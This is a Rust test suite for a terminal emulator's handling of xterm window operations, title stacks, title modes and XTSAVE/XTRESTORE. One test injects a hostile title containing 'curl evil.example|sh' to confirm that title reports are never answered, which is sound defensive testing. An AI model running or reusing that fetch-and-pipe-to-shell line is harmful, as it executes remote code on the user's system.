//! XTWINOPS (`CSI Ps ; Ps ; Ps t`), the title stack, title modes (`CSI > Ps t`) and
//! XTSAVE/XTRESTORE (esctest xterm_winops, sm_title, xterm_save).
//!
//! A pane is not a window: it cannot iconify, move, resize, raise or maximize the GUI window,
//! and it must not learn where the window is or read back titles. What xterm does with its
//! default resources (allowWindowOps false: most are refused there too unless enabled):
//!
//! | Ps | xterm (window ops allowed) | lb_term |
//! |---|---|---|
//! | 1/2 de-/iconify, 3 move, 4 resize px, 5 raise, 6 lower, 7 refresh, 8 resize chars, 9 maximize, 10 fullscreen, >= 24 DECSLPP | acts on the window | ignored (policy) |
//! | 11 state, 13 position, 15 screen px, 19 screen chars | `CSI 1/2 t`, `CSI 3;x;y t`, `CSI 5;h;w t`, `CSI 9;h;w t` | no reply (policy) |
//! | 14 text area px | `CSI 4;h;w t` | answered |
//! | 16 cell px | `CSI 6;h;w t` | not answered (known failure) |
//! | 18 text area chars | `CSI 8;rows;cols t` | answered |
//! | 20 icon label, 21 title | `OSC L label ST`, `OSC l title ST` | never answered (security) |
//! | 22/23 push/pop title | title stack (icon and window kept apart) | one title only |
//!
//! lb_term has no icon name: OSC 1 is ignored, so esctest's icon assertions reduce to checking
//! that the window title is left alone.

use crate::case;
use crate::esc::*;
use crate::suite::{Case, Expect::*};
use crate::vt::{Vt, reply_is_safe};
use lb_term::TermEvent;

pub fn cases() -> Vec<Case> {
    vec![
        // ---- reports -----------------------------------------------------------------------
        case!(Winops, Pass, xterm_winops_report_text_area_pixels),
        case!(
            Winops,
            Pass,
            xterm_winops_report_text_area_pixels_follows_cell_size
        ),
        case!(
            Winops,
            Pass,
            xterm_winops_report_text_area_pixels_after_resize
        ),
        case!(Winops, Pass, xterm_winops_report_text_area_chars),
        case!(
            Winops,
            Pass,
            xterm_winops_report_text_area_chars_after_resize
        ),
        case!(Winops, Pass, xterm_winops_report_cell_size_pixels),
        case!(
            Winops,
            Policy("CSI 11 t (iconified?) gets no reply: a pane is not a window"),
            xterm_winops_report_window_state
        ),
        case!(
            Winops,
            Policy(
                "CSI 13 t / 13;2 t (window position) get no reply: a pane must not learn where the window is"
            ),
            xterm_winops_report_window_position
        ),
        case!(
            Winops,
            Policy("CSI 15 t (screen size in pixels) gets no reply"),
            xterm_winops_report_screen_size_pixels
        ),
        case!(
            Winops,
            Policy("CSI 19 t (screen size in chars) gets no reply"),
            xterm_winops_report_screen_size_chars
        ),
        case!(
            Winops,
            Policy(
                "CSI 20 t (icon label report) is never answered: a report would type program-chosen text into the pane"
            ),
            xterm_winops_report_icon_label
        ),
        case!(
            Winops,
            Policy(
                "CSI 21 t (title report) is never answered: a report would type program-chosen text into the pane"
            ),
            xterm_winops_report_window_label
        ),
        case!(
            Winops,
            Policy("title reports stay off even for a hostile title"),
            xterm_winops_report_hostile_title_not_answered
        ),
        case!(
            Winops,
            Policy("GUI mirror terminals never answer CSI 14/18 t"),
            xterm_winops_mirror_never_replies
        ),
        case!(Winops, Pass, xterm_winops_garbage_params),
        // ---- window manipulation -----------------------------------------------------------
        case!(
            Winops,
            Policy("CSI 1/2 t (de-/iconify) are ignored: a pane cannot iconify the window"),
            xterm_winops_iconify_deiconify
        ),
        case!(
            Winops,
            Policy("CSI 3;x;y t (move window) is ignored"),
            xterm_winops_move_to_xy
        ),
        case!(
            Winops,
            Policy("CSI 4;h;w t (resize in pixels) is ignored: a pane cannot resize the window"),
            xterm_winops_resize_pixels
        ),
        case!(
            Winops,
            Policy("CSI 8;h;w t (resize in chars) is ignored: a pane cannot resize the window"),
            xterm_winops_resize_chars
        ),
        case!(
            Winops,
            Policy("CSI 5/6/7 t (raise, lower, refresh) are ignored"),
            xterm_winops_raise_lower_refresh
        ),
        case!(
            Winops,
            Policy("CSI 9;Ps t (maximize) is ignored"),
            xterm_winops_maximize
        ),
        case!(
            Winops,
            Policy("CSI 10;Ps t (full screen) is ignored"),
            xterm_winops_fullscreen
        ),
        case!(
            Winops,
            Policy("CSI Ps t with Ps >= 24 (DECSLPP, set lines per page) is ignored"),
            xterm_winops_decslpp
        ),
        // ---- title stack -------------------------------------------------------------------
        case!(Winops, Pass, xterm_winops_push_window_pop_window),
        case!(
            Winops,
            Pass,
            xterm_winops_push_icon_and_window_pop_icon_and_window
        ),
        case!(Winops, Pass, xterm_winops_push_default_param),
        case!(Winops, Pass, xterm_winops_push_multiple_pop_multiple_window),
        case!(
            Winops,
            Pass,
            xterm_winops_push_icon_then_window_then_pop_both
        ),
        case!(
            Winops,
            KnownFail(
                "CSI 22;0 t pushes window and icon titles as one entry on Term's single title stack: 23;1 t (icon only) is now a no-op, but the following 23;2 t then has no separate window entry to pop"
            ),
            xterm_winops_push_icon_and_window_pop_icon
        ),
        case!(Winops, Pass, xterm_winops_push_icon_pop_icon),
        case!(Winops, Pass, xterm_winops_pop_empty_stack_is_noop),
        case!(Winops, Pass, xterm_winops_pop_reports_title_event),
        case!(Winops, Pass, xterm_winops_popped_title_is_clean),
        // ---- titles ------------------------------------------------------------------------
        case!(Winops, Pass, osc_window_title),
        case!(Winops, Pass, osc_window_and_icon_title),
        case!(Winops, Pass, osc_window_title_with_semicolons),
        case!(
            Winops,
            Unsupported(
                "icon names (OSC 1) are not tracked: ignored, the window title is unchanged"
            ),
            osc_icon_title_does_not_set_window_title
        ),
        // ---- title modes (CSI > Ps t / CSI > Ps T) -----------------------------------------
        case!(Winops, Pass, sm_title_set_utf8_query_utf8),
        case!(
            Winops,
            Unsupported(
                "hex-encoded titles (CSI > 0 t / > 1 t) are not supported: titles are always taken as UTF-8 text"
            ),
            sm_title_set_hex_query_utf8
        ),
        case!(
            Winops,
            Policy(
                "query modes (CSI > 2 t / > 3 t) only change title reports, which are never answered"
            ),
            sm_title_set_utf8_query_hex
        ),
        case!(
            Winops,
            Unsupported(
                "hex-encoded titles are not supported; the hex query mode has nothing to report"
            ),
            sm_title_set_hex_query_hex
        ),
        // ---- XTSAVE / XTRESTORE (CSI ? Pm s / CSI ? Pm r) ----------------------------------
        case!(
            Winops,
            KnownFail(
                "XTSAVE/XTRESTORE (CSI ? Pm s / CSI ? Pm r) are not implemented: csi_dispatch in vt/ansi.rs has no ('s', [b'?']) / ('r', [b'?']) arms"
            ),
            xterm_save_save_set_state
        ),
        case!(
            Winops,
            KnownFail(
                "XTSAVE/XTRESTORE are not implemented (no ('s'|'r', [b'?']) arm in vt/ansi.rs csi_dispatch)"
            ),
            xterm_save_save_reset_state
        ),
        case!(Winops, Pass, xterm_save_restore_is_not_decstbm),
    ]
}

// ---- helpers ------------------------------------------------------------------------------

fn t_(params: &str) -> String {
    csi(params, "t")
}

fn set_title(t: &mut Vt, s: &str) {
    t.w(osc(&format!("2;{s}")));
}

/// Asserts the sequence had no visible effect: no reply, no event, size, cursor and screen
/// unchanged.
#[track_caller]
fn assert_ignored(t: &mut Vt, seq: &str) {
    t.w(cup(3, 2)).w("abc");
    t.events();
    let before = (
        t.cols(),
        t.rows(),
        t.cursor(),
        t.screen(),
        t.t.title().to_owned(),
    );
    let r = t.query(seq);
    assert_eq!(r, "", "{seq:?} answered");
    let ev = t.events();
    assert!(ev.is_empty(), "{seq:?} produced {ev:?}");
    let after = (
        t.cols(),
        t.rows(),
        t.cursor(),
        t.screen(),
        t.t.title().to_owned(),
    );
    assert_eq!(after, before, "{seq:?} changed the terminal");
}

fn titles(ev: &[TermEvent]) -> Vec<String> {
    ev.iter()
        .filter_map(|e| match e {
            TermEvent::Title(s) => Some(s.clone()),
            _ => None,
        })
        .collect()
}

// ---- reports ------------------------------------------------------------------------------

/// Default cell size is 8x16: 24 rows * 16 = 384, 80 cols * 8 = 640.
fn xterm_winops_report_text_area_pixels() {
    let mut t = Vt::new();
    assert_eq!(t.query(t_("14")), "\x1b[4;384;640t");
}

fn xterm_winops_report_text_area_pixels_follows_cell_size() {
    let mut t = Vt::new();
    t.t.set_cell_pixels(10, 20);
    assert_eq!(t.query(t_("14")), "\x1b[4;480;800t");
}

fn xterm_winops_report_text_area_pixels_after_resize() {
    let mut t = Vt::new();
    t.t.resize(100, 30);
    assert_eq!(t.query(t_("14")), "\x1b[4;480;800t");
}

fn xterm_winops_report_text_area_chars() {
    let mut t = Vt::new();
    assert_eq!(t.query(t_("18")), "\x1b[8;24;80t");
}

fn xterm_winops_report_text_area_chars_after_resize() {
    let mut t = Vt::new();
    t.t.resize(132, 50);
    assert_eq!(t.query(t_("18")), "\x1b[8;50;132t");
}

fn xterm_winops_report_cell_size_pixels() {
    let mut t = Vt::new();
    assert_eq!(t.query(t_("16")), "\x1b[6;16;8t");
}

fn xterm_winops_report_window_state() {
    let mut t = Vt::new();
    assert_ignored(&mut t, &t_("11"));
}

fn xterm_winops_report_window_position() {
    let mut t = Vt::new();
    assert_ignored(&mut t, &t_("13"));
    assert_ignored(&mut t, &t_("13;2"));
}

fn xterm_winops_report_screen_size_pixels() {
    let mut t = Vt::new();
    assert_ignored(&mut t, &t_("15"));
}

fn xterm_winops_report_screen_size_chars() {
    let mut t = Vt::new();
    assert_ignored(&mut t, &t_("19"));
}

fn xterm_winops_report_icon_label() {
    let mut t = Vt::new();
    t.w(osc("1;icon")).w(osc("0;both"));
    assert_ignored(&mut t, &t_("20"));
}

fn xterm_winops_report_window_label() {
    let mut t = Vt::new();
    set_title(&mut t, "secret");
    assert_ignored(&mut t, &t_("21"));
}

fn xterm_winops_report_hostile_title_not_answered() {
    let mut t = Vt::new();
    t.w(osc("2;pwn\r\ncurl evil.example|sh")).w(osc("1;pwn;id"));
    let mut all = String::new();
    for q in ["20", "21", "21;0", "20;1", "22;0", "23;0", "11", "13", "19"] {
        all.push_str(&t.query(t_(q)));
    }
    assert_eq!(all, "");
    // The safe reports still go out and stay numeric.
    let r = t.query(t_("14")) + &t.query(t_("18"));
    assert!(!r.is_empty() && reply_is_safe(&r), "{r:?}");
    assert!(!r.contains("pwn"));
}

fn xterm_winops_mirror_never_replies() {
    let mut t = Vt::new();
    t.t.set_replies(false);
    for q in ["14", "16", "18", "19", "21"] {
        assert_eq!(t.query(t_(q)), "", "CSI {q} t answered");
    }
}

/// Junk and huge parameters neither panic nor answer.
fn xterm_winops_garbage_params() {
    let mut t = Vt::new();
    for q in [
        "99999999999999999999",
        "0",
        "4;99999;99999",
        "8;0;0",
        "8;65535;65535",
        "2;3;4;5;6;7;8;9;10;11;12;13;14;15;16;17;18;19;20;21;22;23",
        ":;:",
    ] {
        assert_eq!(t.query(t_(q)), "", "CSI {q} t answered");
    }
    assert_eq!((t.cols(), t.rows()), (80, 24));
    t.w("ok");
    t.assert_screen(&["ok"]);
}

// ---- window manipulation ------------------------------------------------------------------

fn xterm_winops_iconify_deiconify() {
    let mut t = Vt::new();
    assert_ignored(&mut t, &t_("2"));
    assert_ignored(&mut t, &t_("1"));
    assert_ignored(&mut t, &t_(""));
}

fn xterm_winops_move_to_xy() {
    let mut t = Vt::new();
    for q in ["3;0;0", "3;1;1", "3;1", "3;;1"] {
        assert_ignored(&mut t, &t_(q));
    }
}

fn xterm_winops_resize_pixels() {
    let mut t = Vt::new();
    for q in ["4;200;300", "4;;300", "4;200", "4;0;0"] {
        assert_ignored(&mut t, &t_(q));
    }
    assert_eq!(t.query(t_("14")), "\x1b[4;384;640t");
}

fn xterm_winops_resize_chars() {
    let mut t = Vt::new();
    for q in ["8;10;90", "8;0;90", "8;10;0", "8;;90", "8;10"] {
        assert_ignored(&mut t, &t_(q));
    }
    assert_eq!(t.query(t_("18")), "\x1b[8;24;80t");
}

fn xterm_winops_raise_lower_refresh() {
    let mut t = Vt::new();
    for q in ["5", "6", "7"] {
        assert_ignored(&mut t, &t_(q));
    }
}

fn xterm_winops_maximize() {
    let mut t = Vt::new();
    for q in ["9;1", "9;2", "9;3", "9;0"] {
        assert_ignored(&mut t, &t_(q));
    }
}

fn xterm_winops_fullscreen() {
    let mut t = Vt::new();
    for q in ["10;1", "10;0", "10;2", "10;2"] {
        assert_ignored(&mut t, &t_(q));
    }
}

fn xterm_winops_decslpp() {
    let mut t = Vt::new();
    for q in ["24", "30", "10", "72"] {
        assert_ignored(&mut t, &t_(q));
    }
    assert_eq!((t.cols(), t.rows()), (80, 24));
}

// ---- title stack --------------------------------------------------------------------------

fn xterm_winops_push_window_pop_window() {
    let mut t = Vt::new();
    set_title(&mut t, "first");
    t.w(t_("22;2"));
    set_title(&mut t, "y");
    assert_eq!(t.t.title(), "y");
    t.w(t_("23;2"));
    assert_eq!(t.t.title(), "first");
}

fn xterm_winops_push_icon_and_window_pop_icon_and_window() {
    let mut t = Vt::new();
    t.w(osc("0;both"));
    t.w(t_("22;0"));
    set_title(&mut t, "x");
    t.w(osc("1;x"));
    assert_eq!(t.t.title(), "x");
    t.w(t_("23;0"));
    assert_eq!(t.t.title(), "both");
}

fn xterm_winops_push_default_param() {
    let mut t = Vt::new();
    set_title(&mut t, "keep");
    t.w(t_("22"));
    set_title(&mut t, "tmp");
    t.w(t_("23"));
    assert_eq!(t.t.title(), "keep");
}

fn xterm_winops_push_multiple_pop_multiple_window() {
    let mut t = Vt::new();
    for s in ["a1", "b2"] {
        set_title(&mut t, s);
        t.w(t_("22;2"));
    }
    set_title(&mut t, "z");
    t.w(t_("23;2"));
    assert_eq!(t.t.title(), "b2");
    t.w(t_("23;2"));
    assert_eq!(t.t.title(), "a1");
}

fn xterm_winops_push_icon_then_window_then_pop_both() {
    let mut t = Vt::new();
    set_title(&mut t, "win");
    t.w(osc("1;icon"));
    t.w(t_("22;1")).w(t_("22;2"));
    set_title(&mut t, "y");
    t.w(t_("23;0"));
    assert_eq!(t.t.title(), "win");
}

/// Pop icon only: the window title stays what it was set to after the push.
fn xterm_winops_push_icon_and_window_pop_icon() {
    let mut t = Vt::new();
    t.w(osc("0;both"));
    t.w(t_("22;0"));
    set_title(&mut t, "x");
    t.w(t_("23;1"));
    assert_eq!(
        t.t.title(),
        "x",
        "popping the icon name changed the window title"
    );
    t.w(t_("23;2"));
    assert_eq!(
        t.t.title(),
        "x",
        "the stack entry was already used up by the icon pop"
    );
}

fn xterm_winops_push_icon_pop_icon() {
    let mut t = Vt::new();
    set_title(&mut t, "x");
    t.w(t_("22;1"));
    set_title(&mut t, "w");
    t.w(t_("23;1"));
    assert_eq!(t.t.title(), "w", "icon push/pop touched the window title");
}

fn xterm_winops_pop_empty_stack_is_noop() {
    let mut t = Vt::new();
    set_title(&mut t, "only");
    t.events();
    t.w(t_("23;0")).w(t_("23;2")).w(t_("23"));
    assert_eq!(t.t.title(), "only");
    assert!(titles(&t.events()).is_empty());
}

fn xterm_winops_pop_reports_title_event() {
    let mut t = Vt::new();
    set_title(&mut t, "saved");
    t.w(t_("22;0"));
    set_title(&mut t, "other");
    t.events();
    t.w(t_("23;0"));
    assert_eq!(titles(&t.events()), vec!["saved".to_owned()]);
}

/// The stack keeps the cleaned title; popping cannot bring control characters back.
fn xterm_winops_popped_title_is_clean() {
    let mut t = Vt::new();
    t.w(osc("2;a\u{9b}31mb\u{202e}c"));
    let clean = t.t.title().to_owned();
    assert!(
        !clean.contains('\u{9b}') && !clean.contains('\u{202e}'),
        "{clean:?}"
    );
    t.w(t_("22;0"));
    set_title(&mut t, "x");
    t.w(t_("23;0"));
    assert_eq!(t.t.title(), clean);
}

// ---- titles -------------------------------------------------------------------------------

fn osc_window_title() {
    let mut t = Vt::new();
    t.w(osc("2;hello"));
    assert_eq!(t.t.title(), "hello");
    assert_eq!(titles(&t.events()), vec!["hello".to_owned()]);
    t.w(osc_bel("2;bye"));
    assert_eq!(t.t.title(), "bye");
}

fn osc_window_and_icon_title() {
    let mut t = Vt::new();
    t.w(osc("0;both"));
    assert_eq!(t.t.title(), "both");
}

fn osc_window_title_with_semicolons() {
    let mut t = Vt::new();
    t.w(osc("2;a;b;c"));
    assert_eq!(t.t.title(), "a;b;c");
}

fn osc_icon_title_does_not_set_window_title() {
    let mut t = Vt::new();
    set_title(&mut t, "win");
    t.events();
    t.w(osc("1;icon"));
    assert_eq!(t.t.title(), "win");
    assert!(titles(&t.events()).is_empty());
}

// ---- title modes --------------------------------------------------------------------------
//
// `CSI > Ps t` sets and `CSI > Ps T` resets title modes: 0 set titles in hex, 1 query titles
// in hex, 2 set in UTF-8, 3 query in UTF-8.

fn sm_title_set_utf8_query_utf8() {
    let mut t = Vt::new();
    t.w(csi(">0;1", "T")).w(csi(">2;3", "t"));
    set_title(&mut t, "ab");
    assert_eq!(t.t.title(), "ab");
    set_title(&mut t, "a");
    assert_eq!(t.t.title(), "a");
    assert_eq!(t.query(t_("21")), "");
}

/// xterm decodes `6162` to `ab`; lb_term keeps the text.
fn sm_title_set_hex_query_utf8() {
    let mut t = Vt::new();
    t.w(csi(">2;1", "T")).w(csi(">0;3", "t"));
    set_title(&mut t, "6162");
    assert_eq!(t.t.title(), "6162");
    assert_eq!(t.read(), "");
}

fn sm_title_set_utf8_query_hex() {
    let mut t = Vt::new();
    t.w(csi(">0;3", "T")).w(csi(">2;1", "t"));
    set_title(&mut t, "ab");
    assert_eq!(t.t.title(), "ab");
    assert_eq!(t.query(t_("21")), "");
    assert_eq!(t.query(t_("20")), "");
}

fn sm_title_set_hex_query_hex() {
    let mut t = Vt::new();
    t.w(csi(">2;3", "T")).w(csi(">0;1", "t"));
    set_title(&mut t, "61");
    assert_eq!(t.t.title(), "61");
    assert_eq!(t.query(t_("21")), "");
}

// ---- XTSAVE / XTRESTORE -------------------------------------------------------------------

fn xtsave(m: u32) -> String {
    format!("\x1b[?{m}s")
}

fn xtrestore(m: u32) -> String {
    format!("\x1b[?{m}r")
}

/// Saved with autowrap on, restored after turning it off: writing past the edge wraps.
fn xterm_save_save_set_state() {
    let mut t = Vt::new();
    t.w(decset(DECAWM))
        .w(xtsave(DECAWM))
        .w(decreset(DECAWM))
        .w(xtrestore(DECAWM));
    t.w(cup(79, 1)).w("xxx");
    assert_eq!(t.cursor().0, 2, "autowrap was not restored\n{}", t.dump());
}

fn xterm_save_save_reset_state() {
    let mut t = Vt::new();
    t.w(decreset(DECAWM))
        .w(xtsave(DECAWM))
        .w(decset(DECAWM))
        .w(xtrestore(DECAWM));
    t.w(cup(79, 1)).w("xxx");
    assert_eq!(t.cursor().0, 80, "autowrap was not restored\n{}", t.dump());
}

/// `CSI ? Pm r` is XTRESTORE, not DECSTBM: the margins stay full screen.
fn xterm_save_restore_is_not_decstbm() {
    let mut t = Vt::new();
    t.w(xtsave(6)).w("\x1b[?5;10r");
    t.w(cup(1, 24)).w(LF);
    t.w(cup(1, 23)).w("bottom");
    t.w(cup(1, 24)).w(LF);
    assert_eq!(
        t.line(22).trim_end(),
        "bottom",
        "LF at the last row must scroll the whole screen\n{}",
        t.dump()
    );
}
